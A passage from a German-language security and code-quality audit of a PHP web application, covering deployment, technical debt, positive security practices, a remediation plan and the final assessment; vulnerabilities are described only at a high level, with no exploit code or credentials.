- Kein README im Projektroot (kein Setup-/Installationsleitfaden für neue Entwickler außerhalb der
  verstreuten `_readme/*.md`-Einzeldateien).
- Keine API-Dokumentation (die Anwendung exponiert intern genutzte JSON-Endpunkte, z. B. für
  Live-Suche, ohne dokumentiertes Vertragsformat).
- Keine zusammenhängende Datenbankschema-Dokumentation über `_docs/datenbankstruktur.md` hinaus
  (dessen Aktualität gegenüber 239 Migrationen nicht geprüft wurde).
- Keine Docblocks/PHPDoc-Typannotationen in nennenswertem Umfang in den geprüften Dateien — PHP-
  native Typdeklarationen (`strict_types`, Parametertypen) sind vorhanden und übernehmen einen Teil
  dieser Funktion, ersetzen aber keine Verhaltensdokumentation für komplexe Fachfunktionen.

**Einschätzung zur Übernehmbarkeit:** Ein neuer Entwickler könnte anhand von
`_docs/struktur-roadmap.md` die Architekturabsicht gut verstehen, würde aber ohne mündliche
Einführung vermutlich lange brauchen, um sich im 59.715-Zeilen-Monolithen zu orientieren — dort
existiert keine Inhaltsübersicht außer der Grep-Suche selbst.

---

## 20. Deployment und Betrieb

- **Kein CI/CD-Setup** im Repository gefunden (kein `.github/workflows`, kein `.gitlab-ci.yml`, kein
  Deployment-Skript außerhalb der VS-Code-SFTP-Erweiterungskonfiguration).
- **Deployment erfolgt über unverschlüsseltes FTP** mit einem im Repository versionierten
  Klartext-Passwort (FINDING-002) — der gravierendste Betriebssicherheits-Befund dieses Audits.
- **Kein Migration-Runner**, Schema wird teils zur Laufzeit im Request-Pfad repariert (siehe
  Abschnitt 15) — vom Team selbst als offenes Risiko dokumentiert (`_docs/security-risiken.md`,
  Punkt 11).
- **Cron-Jobs:** Alle sechs Cron-Endpunkte (`contact-data-completion`, `lead-calendar-sync`,
  `monthly-vat-check`, `mssql-address-jobs`, `revenue-import`, `sales-reminders`) unterstützen sowohl
  CLI- als auch HTTP-Aufruf und sind durchgängig mit einem pro Job zufällig generierten,
  `hash_equals()`-geprüften Secret geschützt, das bei fehlender Konfiguration **fail-closed** mit
  HTTP 403 reagiert — solide Umsetzung. Einzige Ausnahme: `revenue_import_cron_key` wird anders als
  alle übrigen Cron-Keys nicht automatisch generiert (FINDING-033, Niedrig).
- **Keine erkennbare Trennung zwischen Entwicklungs-, Test- und Produktionsumgebung** im Code selbst
  (eine `.env` pro Installation, `APP_ENV=local` aktuell gesetzt, aber wie in FINDING-024 gezeigt,
  wertet der Code `APP_ENV`/`APP_DEBUG` nicht aus, um Verhalten zwischen den Umgebungen zu
  unterscheiden).
- **Health-Checks/Monitoring:** siehe FINDING-031 (Abschnitt 17) — nicht vorhanden.
- **Zero-Downtime-Fähigkeit** kann anhand des Codes nicht bewertet werden (abhängig vom tatsächlichen
  Deployment-Mechanismus, der außerhalb des Repositorys liegt); die Laufzeit-Schema-Selbstheilung
  (Abschnitt 15) ist tendenziell ein Risiko für Zero-Downtime-Deployments, da ein DDL-Statement
  während eines laufenden Requests andere gleichzeitige Requests beeinträchtigen kann.

### FINDING-033: `revenue_import_cron_key` wird nicht automatisch generiert

- **Kategorie:** Sicherheit / Betrieb
- **Schweregrad:** Niedrig
- **Status:** Bestätigt
- **Datei:** `app/Admin/RevenueModule.php` (nahe Zeile 373), vgl. `public/index.php:47464` (Positivbeispiel)
- **Aufwand:** Sehr gering

#### Beschreibung

Alle übrigen Cron-Keys (`monthly_vat_check_cron_key`, `contact_data_completion_cron_key`,
`mssql_address_queue_cron_key`, `address0_bmd_import_cron_key`, `lead_calendar_cron_key`) werden
beim ersten Öffnen der jeweiligen Einstellungsseite automatisch mit `bin2hex(random_bytes(20))`
erzeugt. `revenue_import_cron_key` zeigt stattdessen nur ein leeres Feld mit Platzhaltertext — ein
Administrator muss selbst einen zufälligen Wert eintragen. Die Prüfung selbst bleibt fail-closed
(leerer Key → HTTP 403), es besteht also aktuell keine akute Lücke, aber ein schwächeres Muster als
im Rest der Anwendung.

#### Empfehlung

Analog zu den anderen Cron-Keys beim ersten Rendern der Einstellungsseite automatisch generieren.

---

## 21. Technische Schulden

Zusammengefasste, bereits an anderer Stelle im Bericht begründete Schuldenposten:

1. **Monolith `public/index.php`** (Abschnitt 5, 10) — größter Einzelposten, aktiv und mit
   sinnvollem Plan in Abbau begriffen.
2. **Fehlende automatisierte Tests** (Abschnitt 18) — verlangsamt und riskiert jede weitere
   Migrationsphase der eigenen Roadmap.
3. **Fehlende `FOREIGN KEY`-Constraints** (FINDING-022) — Datenintegritätsschuld, die mit
   wachsendem Datenbestand teurer zu beheben wird.
4. **Fehlender Migration-Runner** (Abschnitt 15/20) — vom Team selbst dokumentiert.
5. **288 Einzel-Changelog-Dateien statt eines geführten Änderungsprotokolls** sowie versionierte
   Asset-Dateinamen (`_readme/`, Abschnitt 11) — vom Team selbst als Phase 8 der Roadmap erkannt.
6. **Kein `composer.lock`** (FINDING-019) — kleine, aber sehr günstig zu behebende Schuld.
7. **Doppelte/inkonsistente Autorisierungsprüfung durch `require_admin()`** (FINDING-017) —
   architektonische Schuld mit bereits mehrfach nachgewiesenen konkreten Folgeschäden
   (FINDING-004–006, 015–016).

---

## 22. Positive Aspekte

Es ist ausdrücklich hervorzuheben, dass die Codebasis in mehreren sicherheitskritischen Bereichen
überdurchschnittlich sorgfältig gearbeitet ist:

- **CSRF-Schutz** ist global, konsistent und korrekt umgesetzt (`hash_equals()`-Vergleich,
  256-Bit-Token, saubere Ausnahmebehandlung für Fetch-basierte JSON-Endpunkte) — vor dem gesamten
  Routing, sowohl im Legacy- als auch im neuen Pfad.
- **SQL-Injection-Hygiene** ist trotz der Größe des Monolithen durchgängig stark: in allen
  Teilprüfungen (Core-Layer, Controller, Services, MSSQL-Integration, Legacy-Monolith-Stichprobe)
  wurde konsequent Named-Placeholder-Parametrisierung verwendet; dynamische SQL-Fragmente stammen
  ausschließlich aus Schema-Introspektion oder festen Whitelists, nie direkt aus Request-Daten.
- **Passwort-Hashing** verwendet durchgängig `password_hash()`/`PASSWORD_DEFAULT` — keine veralteten
  Hashverfahren im sicherheitsrelevanten Pfad gefunden.
- **WebAuthn/Passkey-Implementierung** (`app/Auth/WebAuthn.php`, `Cbor.php`) ist für eine
  Eigenentwicklung bemerkenswert sorgfältig: prüft Typ, Challenge (`hash_equals`), Origin, RP-ID-Hash,
  User-Presence-/User-Verification-Flags bei Registrierung und Assertion, wertet den
  Signatur-Counter zur Klon-Erkennung aus und beschränkt sich korrekt auf ES256/RS256.
  Geräte-Widerruf wird bei **jedem** Request erneut geprüft (`Auth::deviceCredentialStillValid()`),
  nicht nur beim Login.
- **Datei-Uploads** verwenden durchgängig zufällige Server-Dateinamen (`bin2hex(random_bytes(...))`),
  MIME-/Endungsprüfung, Speicherung außerhalb des direkten Webroots und `is_uploaded_file()`-Prüfung
  vor `move_uploaded_file()` — an allen geprüften Stellen konsistent (Ausnahme: SVG-Sonderfall,
  FINDING-011).
- **Cron-Endpunkte** sind durchgängig mit zufälligen, `hash_equals()`-geprüften Secrets abgesichert
  und reagieren fail-closed.
- **Offene-Weiterleitung-Schutz** (`Auth::safeIntendedUrl()`) ist gut durchdacht: lehnt absolute
  URLs, Backslashes und Kontrollzeichen ab und schließt Auth-Routen selbst explizit als Rückkehrziel
  aus.
- **SSRF-Angriffsfläche** ist durch konsequente Verwendung fest kodierter Zielhosts (Nominatim, VIES,
  BMWET/EZB) bzw. admin-konfigurierter (nicht request-gesteuerter) OSRM-Basis-URLs praktisch
  nicht vorhanden.
- **Pfadtraversal-Schutz** bei Datei-Downloads/-Importen wird konsequent über `realpath()`-
  Präfixvergleiche, serverseitige Whitelists aus `scandir()`-Ergebnissen oder DB-ID-Lookups statt
  direkter Pfadkonstruktion aus Nutzereingaben umgesetzt.
- **Das Team führt bereits eigene, qualitativ hochwertige Sicherheits- und Architekturdokumentation**
  (`_docs/security-risiken.md`, `_docs/struktur-roadmap.md`) mit konkreten Prüfkriterien,
  Verantwortlichkeiten und einem nachweislich funktionierenden Umsetzungsprozess (mehrere zuvor
  kritische Punkte sind bereits behoben) — das ist selten und ein starkes Signal für
  Verbesserungsfähigkeit des Teams.
- **Partial-Failure-Isolation bei Importen**: `RevenueService::scanAndImport()` und
  `Address0ImportAnalysisService` kapseln jede Datei/Zeile in eigene Try-Catch-/Transaktionsblöcke,
  sodass ein fehlerhafter Datensatz nicht den gesamten Importlauf gefährdet.

---

## 23. Empfohlene Zielarchitektur

Die im Repository bereits vorhandene `_docs/struktur-roadmap.md` beschreibt eine sinnvolle,
inkrementelle Zielarchitektur (Router → Controller → Service → View, mit Asset-Konsolidierung und
Migration-Runner als spätere Phasen). Dieses Audit schließt sich dieser Zielarchitektur an und
ergänzt zwei Punkte, die in der Roadmap noch nicht explizit enthalten sind:

1. **Zentrale Autorisierungs-Middleware statt verstreuter `Auth::requirePermission()`-Aufrufe**
   (siehe FINDING-017): Routen sollten ihre benötigte Permission deklarativ in `routes.php`
   angeben, sodass `Router::dispatch()` sie zentral und "fail closed" erzwingt, statt sich auf die
   Disziplin jeder einzelnen Controller-Methode zu verlassen. Für den verbleibenden Legacy-Teil ist
   ein Lint-Skript (Abgleich `if ($path === ...)`-Blöcke gegen erwartete Berechtigungsprüfung)
   ein realistischer Zwischenschritt.
2. **Test-Sicherheitsnetz parallel zur Strukturmigration** (siehe Abschnitt 18): Jede in der Roadmap
   migrierte Route sollte ab sofort einen begleitenden Test erhalten — das senkt das Risiko der
   ohnehin geplanten Refactorings erheblich und ist deutlich günstiger, wenn es parallel zur Migration
   statt nachträglich eingeführt wird.

---

## 24. Priorisierter Maßnahmenplan

Siehe separate Datei `CODE_AUDIT_TASKS.md` für die vollständige, einzeln abarbeitbare Taskliste.
Empfohlene Reihenfolge auf hoher Ebene:

1. FTP-Passwort rotieren und aus Git entfernen (FINDING-002) — sofort, unabhängig von allem anderen.
2. Root-`.htaccess` um Deny-Regeln ergänzen und Document-Root-Konfiguration serverseitig verifizieren
   (FINDING-003).
3. `editorjs_html()`-Sanitizer härten (FINDING-001) — höchste technische Priorität dieses Audits.
4. Fehlende Berechtigungsprüfungen ergänzen (FINDING-004, 005, 006, 015, 016) — jeweils Aufwand
   "Sehr gering" bis "Gering", hoher Sicherheitsgewinn.
5. Audit-Log-Redaction-Lücke schließen (FINDING-007, 018).
6. Brute-Force-/Rate-Limiting für Login und 2FA ergänzen (FINDING-008, 009).
7. Übrige Hoch-/Mittel-Findings gemäß Taskliste abarbeiten.
8. Parallel: laufende Strukturmigration (`_docs/struktur-roadmap.md`) und Testaufbau (Abschnitt 18)
   fortsetzen bzw. beginnen.

### Quick Wins

Änderungen mit sehr geringem Aufwand und deutlichem Sicherheitsgewinn:

- FINDING-004, 015, 016: je eine Zeile (`Auth::requirePermission(...)`) ergänzen.
- FINDING-006: eine Zeile ergänzen plus neue Permission anlegen.
- FINDING-010: eine Codepassage (Debug-Ausgabe) entfernen.
- FINDING-025: `PHP_SAPI`-Guard in drei Dateien ergänzen (kopieren aus bestehendem Muster).
- FINDING-033: Cron-Key-Generierung nach bestehendem Muster kopieren.
- FINDING-019: `composer.lock` einmalig erzeugen und committen.

### Kritischer Pfad

FINDING-002 (Secret-Rotation) und FINDING-003 (Server-Konfiguration verifizieren) sind von keinem
anderen Finding abhängig und sollten zuerst und unabhängig vom restlichen Plan erledigt werden, da
sie außerhalb des Anwendungscodes liegende Risiken betreffen, die durch Code-Änderungen allein nicht
vollständig geschlossen werden. FINDING-001 (XSS-Sanitizer) ist technisch unabhängig, aber am
höchsten priorisiert, da es die größte Angriffsfläche hat (jede Stelle, die `editorjs_html()`
nutzt) und mit FINDING-005 (fehlende Berechtigung, die den Einschleusungsweg öffnet) zusammen den
realistischsten Kompromittierungspfad dieses Audits bildet — beide sollten im selben Arbeitsschritt
behoben werden. FINDING-007/018 (Audit-Log) hängen an derselben Codestelle (`extractRecordId()`,
`sanitizeAuditParams()`) und sollten gemeinsam bearbeitet werden.

### Refactoring-Empfehlungen

**Zwingend notwendig:**
- `editorjs_html()`-Sanitizer (FINDING-001) — Sicherheitslücke, kein optionales Refactoring.
- `Audit::extractRecordId()`/`sanitizeAuditParams()` (FINDING-007, 018) — Sicherheitslücke.

**Empfohlen:**
- `require_admin()` umbenennen bzw. durch deklarative Permission-Prüfung ersetzen (FINDING-017).
- Legacy-Routenblöcke bereits migrierter Routen entfernen (FINDING-029).
- Zentrale Security-Header-Middleware (FINDING-021).

**Optionale Modernisierung:**
- SQL-String-Literale von doppelten auf einfache Anführungszeichen umstellen (FINDING-030).
- `Env::get()`-Operator-Präzedenz bereinigen (FINDING-027).
- Migrationsnummern konsolidieren (FINDING-028).

---

## 25. Schlussbewertung

Wenzel WeConnect ist eine funktional umfangreiche, aktiv gepflegte Anwendung mit einer soliden
sicherheitstechnischen Grundlage in den Kernmechanismen (CSRF, SQL-Parametrisierung, Passwort-
Hashing, WebAuthn) — das ist bei einem selbst entwickelten, framework-losen System dieser Größe
keine Selbstverständlichkeit und spricht für die grundsätzliche Sorgfalt des Entwicklungsteams. Die
Gesamtbewertung "Kritisch" beruht nicht auf struktureller Verwahrlosung, sondern auf einer
überschaubaren Anzahl konkreter, gut lokalisierter und mit vertretbarem Aufwand behebbarer Lücken
(FINDING-001 bis 011), von denen mehrere bereits vom Team selbst in eigener Dokumentation als
"offen" geführt werden. Nach Schließung der Kritisch-/Hoch-Findings dieses Berichts — realistisch
innerhalb weniger Wochen bei fokussierter Bearbeitung gemäß dem in Abschnitt 24 vorgeschlagenen
kritischen Pfad — ist eine Neueinstufung Richtung "Befriedigend" bis "Gut" erreichbar. Die parallel
laufende, selbst initiierte Strukturmigration (`_docs/struktur-roadmap.md`) ist der richtige
langfristige Weg, um die verbleibenden Wartbarkeits- und Testbarkeitsrisiken zu reduzieren, sollte
aber um ein Testsicherheitsnetz ergänzt werden, um das Risiko der Migration selbst zu senken.
